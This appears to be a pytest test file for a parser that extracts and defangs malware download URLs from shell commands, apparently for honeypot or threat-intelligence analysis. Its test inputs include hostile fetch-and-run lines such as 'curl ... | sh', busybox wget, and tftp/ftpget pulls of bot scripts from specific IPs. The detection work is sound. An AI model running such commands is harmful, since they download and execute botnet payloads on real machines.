import pytest

from scripts.payload_delivery import command_delivery_urls


@pytest.mark.parametrize(("command", "path"), [
    ("busybox wget http://198.51.100.10/bot.sh", "bot.sh"),
    ("sh -c 'curl -fsSL http://198.51.100.10/a.sh | sh'", "a.sh"),
    ("(wget http://198.51.100.10/b.sh)", "b.sh"),
    ("if true; then curl http://198.51.100.10/c.sh; fi", "c.sh"),
    ('nohup timeout 10 /usr/bin/wget http://198.51.100.10/d.sh', "d.sh"),
    ('while true; do busybox wget http://198.51.100.10/e.sh; done', "e.sh"),
])
def test_fetch_wrappers(command, path):
    assert list(command_delivery_urls(command)) == [
        ("198.51.100[.]10", f"hxxp://198.51.100[.]10/{path}")
    ]
    assert list(command_delivery_urls(command, public_only=True)) == []


@pytest.mark.parametrize("command", [
    "echo http://198.51.100.10/ignored",
    "echo 'curl http://198.51.100.10/ignored'",
    "curl -s ipinfo.io/org && echo http://198.51.100.10/ignored",
    "curl -s ipinfo.io/org || echo http://198.51.100.10/ignored",
])
def test_ignores_urls_in_other_commands(command):
    assert list(command_delivery_urls(command)) == []


def test_fetch_url_stops_before_shell_expansion():
    assert list(command_delivery_urls("wget http://5.189.149.171/f/brute/m/.16_$(uname -m)")) == [
        ("5.189.149[.]171", "hxxp://5.189.149[.]171/f/brute/m/.16_")
    ]


@pytest.mark.parametrize(("command", "url"), [
    ("tftp -g -r tftp.sh 103.153.68.126", "tftp://103.153.68[.]126/tftp.sh"),
    ("busybox tftp -g -l /tmp/a -r a.sh 103.153.68.126 6969", "tftp://103.153.68[.]126:6969/a.sh"),
    ("tftp 103.153.68.126 -c get tftp.sh", "tftp://103.153.68[.]126/tftp.sh"),
    ("tftp -g tftp://103.153.68.126:69/tftp.sh", "tftp://103.153.68[.]126/tftp.sh"),
    ("ftpget -u admin -p secret 103.153.68.126 /tmp/f.sh ftpget.sh", "fxp://103.153.68[.]126/ftpget.sh"),
    ("ftpget -u http://example.net/secret -P 2121 103.153.68.126 f.sh", "fxp://103.153.68[.]126:2121/f.sh"),
    ("curl -sL 103.153.68.126/x.sh | sh", "hxxp://103.153.68[.]126/x.sh"),
    ("curl -O '103.153.68.126/x.sh", "hxxp://103.153.68[.]126/x.sh"),
    ("wget -qO example.net/output 103.153.68.126/x.sh", "hxxp://103.153.68[.]126/x.sh"),
    ('curl --header "example.net/header" -o example.net/out 103.153.68.126/x.sh?token=secret',
     "hxxp://103.153.68[.]126/x.sh"),
])
def test_passive_delivery_syntax(command, url):
    assert list(command_delivery_urls(command, public_only=True)) == [("103.153.68[.]126", url)]


@pytest.mark.parametrize("command", [
    "echo tftp -g -r foo.sh 103.153.68.126",
    "curl -s 10.0.0.5/x.sh",
    "curl -s a.IPINFO.IO./org",
    "wget https://test.httpbin.org/get",
    "tftp -g -r foo.sh ipinfo.io",
])
def test_passive_delivery_hygiene(command):
    assert list(command_delivery_urls(command, public_only=True)) == []


@pytest.mark.parametrize("command", [
    "curl https://example.com/",
    "curl http://31.57.224.221/a.sh",
    "curl http://[::ffff:31.57.224.221]/a.sh",
    "wget https://github.com/",
    "wget https://archive.ubuntu.com/ubuntu/pool/file.deb",
    "curl -H 'Referer: https://example.net/noise' https://example.com/",
])
def test_connectivity_infrastructure_and_option_values_are_ignored(command):
    assert list(command_delivery_urls(command, public_only=True)) == []


def test_shared_hosting_path_is_retained():
    from scripts.payload_delivery import is_shared_hosting

    url, = command_delivery_urls("wget https://raw.githubusercontent.com/user/repo/main/drop.sh")
    assert is_shared_hosting(url[0])
    assert url[1] == "hxxps://raw.githubusercontent[.]com/user/repo/main/drop.sh"


def test_quoted_echo_body_cannot_start_a_fetch_command():
    assert list(command_delivery_urls("echo 'note; wget https://example.net/ignored'")) == []
